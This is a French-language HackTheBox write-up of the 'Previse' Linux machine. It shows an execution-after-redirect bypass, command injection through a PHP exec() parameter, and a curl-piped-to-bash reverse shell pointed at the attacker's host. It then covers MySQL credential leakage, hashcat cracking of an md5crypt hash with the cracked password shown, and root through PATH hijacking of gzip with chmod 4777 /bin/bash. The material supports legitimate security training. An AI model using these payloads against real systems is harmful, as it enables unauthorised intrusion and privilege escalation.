---
description: >-
  Previse HackTheBox Easy Linux machine writeup covering Web enumeration, Execution After Redirect (EAR) Vulnerability - Skipping Redirects, PHP Source Code Analysis, and Command Injection (RCE), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Previse HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Previse" %}

{% hint style="warning" %}
**Skills:**

* Web Enumeration
* Execution After Redirect (EAR) Vulnerability - Skipping Redirects
* PHP Source Code Analysis
* Command Injection (RCE)
* Information Leakage
* Database Enumeration
* Cracking Hashes
* Abusing Sudoers Privilege + PATH Hijacking \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{FC9269CB-2D1E-46F4-8370-504AE252A1E3}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{C89EC2B0-B6C0-4C4B-ACC1-ED9D83BF5513}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.104 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{C476CFCE-45CE-46A0-A17A-32CBC5275715}.png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap 22,80:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.104 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{FEE26871-2520-47A6-BE7B-AD85467BEE01}.png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

Nous trouvons une page de connexion nécessitant un login et un mot de passe.

<figure><img src="../../../.gitbook/assets/{F19156B0-3E6B-4285-BCD0-055EA349DA4F}.png" alt=""><figcaption></figcaption></figure>

### **Fuzzing des répertoires et fichiers PHP**

Étant donné la présence d'un fichier PHP, il est probable qu'il y en ait d'autres :

```bash
gobuster dir -u http://10.10.11.104/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -x php
```

## **Vulnerability EAR (Execution After Redirect) - Skipping Redirects**

Nous trouvons plusieurs pages contenant du contenu mais redirigeant vers la page de connexion.

<figure><img src="../../../.gitbook/assets/{DE9EB251-F497-4B5B-8B57-57F5F339AB9A}.png" alt=""><figcaption></figcaption></figure>

Nous interceptons la requête à `nav.php` avec Burp Suite et observons une redirection 302.

<figure><img src="../../../.gitbook/assets/{3FFCB145-3398-41F5-8E73-545514CC0E36}.png" alt=""><figcaption></figcaption></figure>

En forçant la réponse à `200 OK`, nous accédons directement à la page `accounts`.

<figure><img src="../../../.gitbook/assets/{9EFBABA3-3B7E-4293-A5D9-27D85800B3E0}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (652).png" alt=""><figcaption></figcaption></figure>

Nous créons une règle dans Burp Suite pour modifier automatiquement les réponses `302 Found` en `200 OK`.

<figure><img src="../../../.gitbook/assets/image (654).png" alt=""><figcaption></figcaption></figure>

Nous créons ensuite un utilisateur `jordan` et nous nous connectons.

<figure><img src="../../../.gitbook/assets/image (655).png" alt=""><figcaption></figcaption></figure>

### **Analyse des fichiers récupérés**

Nous téléchargeons un fichier trouvé sur `/files` :

<figure><img src="../../../.gitbook/assets/image (656).png" alt=""><figcaption></figcaption></figure>

```bash
unzip siteBackup.zip
```

<figure><img src="../../../.gitbook/assets/image (657).png" alt=""><figcaption></figcaption></figure>

Nous trouvons plusieurs fichiers PHP et observons que `logs.php` utilise la fonction `exec()` sans aucune validation :

```bash
$output = exec("/usr/bin/python /opt/scripts/log_process.py {$_POST['delim']}");
```

<figure><img src="../../../.gitbook/assets/image (659).png" alt=""><figcaption></figcaption></figure>

### **Exploitation de la Command Injection (RCE)**

<figure><img src="../../../.gitbook/assets/{EBF128BE-7EE2-48A5-B5B0-F293CF9B9F65}.png" alt=""><figcaption></figcaption></figure>

Nous interceptons la requête vers `file_logs.php` et injectons une commande via le paramètre `delim` :

<pre class="language-bash"><code class="lang-bash"><strong>delim=comma;curl http://10.10.14.50
</strong></code></pre>

Nous recevons une connexion.

<figure><img src="../../../.gitbook/assets/image (660).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell

Nous créons un fichier `index.html` contenant :

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.50/443 0>&1
```

Nous lançons un serveur web Python :

```bash
python3 -m http.server 80
```

Nous mettons en écoute notre machine sur le port 443 :

```bash
nc -nlvp 443
```

Nous exécutons la commande suivante pour récupérer le reverse shell :

```bash
;curl http://10.10.14.50  | bash
```

Nous sommes maintenant l'utilisateur `www-data`.

<figure><img src="../../../.gitbook/assets/image (661).png" alt=""><figcaption></figcaption></figure>

#### **Amélioration du Shell**

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### **Privilege Escalation**

### Pivoting utilisateur m4lwhere

Nous trouvons un fichier contenant des identifiants :

* $user : root
* $passwd : mySQL\_p@ssw0rd!:)

<figure><img src="../../../.gitbook/assets/image (662).png" alt=""><figcaption></figcaption></figure>

Nous nous connectons à la base de données MySQL :

```sql
mysql -u root -p
```

Nous listons les bases de données :

```sql
show databases;
```

Nous trouvons la base `previse`, que nous utilisons:

```sql
use previse;
```

<figure><img src="../../../.gitbook/assets/{94917894-50B8-4782-BF6D-1DD99247FE2E}.png" alt=""><figcaption></figcaption></figure>

Nous explorons la table `accounts` :

```sql
show tables;
describe accounts
```

<figure><img src="../../../.gitbook/assets/image (663).png" alt=""><figcaption></figcaption></figure>

Nous trouvons :

```sql
select username, password from accounts;
```

* username: m4lwhere
* password: $1$🧂llol$DQpmdvnb7EeuO6UaqRItf.

<figure><img src="../../../.gitbook/assets/image (664).png" alt="" width="563"><figcaption></figcaption></figure>

### **Cracking du Hash**

Nous utilisons Hashcat pour le décrypter :

```bash
hashcat -a 0 -m 500 hash /usr/share/wordlists/rockyou.txt
```

Mot de passe trouvé :

* password : ilovecody112235!

<figure><img src="../../../.gitbook/assets/image (665).png" alt=""><figcaption></figcaption></figure>

Nous nous connectons en tant que `m4lwhere`.

<figure><img src="../../../.gitbook/assets/image (666).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{CA605DAA-900C-4943-A489-532AAE7157AB}.png" alt="" width="563"><figcaption></figcaption></figure>

### **PATH Hijacking (gzip)**

Nous listons les permissions sudo :

```bash
sudo -l
```

Nous trouvons un script exécutable en tant que root utilisant `gzip` sans chemin absolu.

<figure><img src="../../../.gitbook/assets/image (667).png" alt=""><figcaption></figcaption></figure>

#### **Création d'un binaire malveillant**

Nous créons un fichier `gzip` malveillant dans `/tmp/` :

```bash
chmod 4777 /bin/bash
```

Nous modifions la variable `PATH` pour prioriser `/tmp/` :

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../../.gitbook/assets/image (668).png" alt=""><figcaption></figcaption></figure>

Nous exécutons le script en tant que root :

```bash
sudo /opt/scripts/access_backup.sh
```

<figure><img src="../../../.gitbook/assets/image (669).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (670).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{602D6D2C-0552-4E1F-8CC6-AE0C3846B2BF}.png" alt=""><figcaption></figcaption></figure>
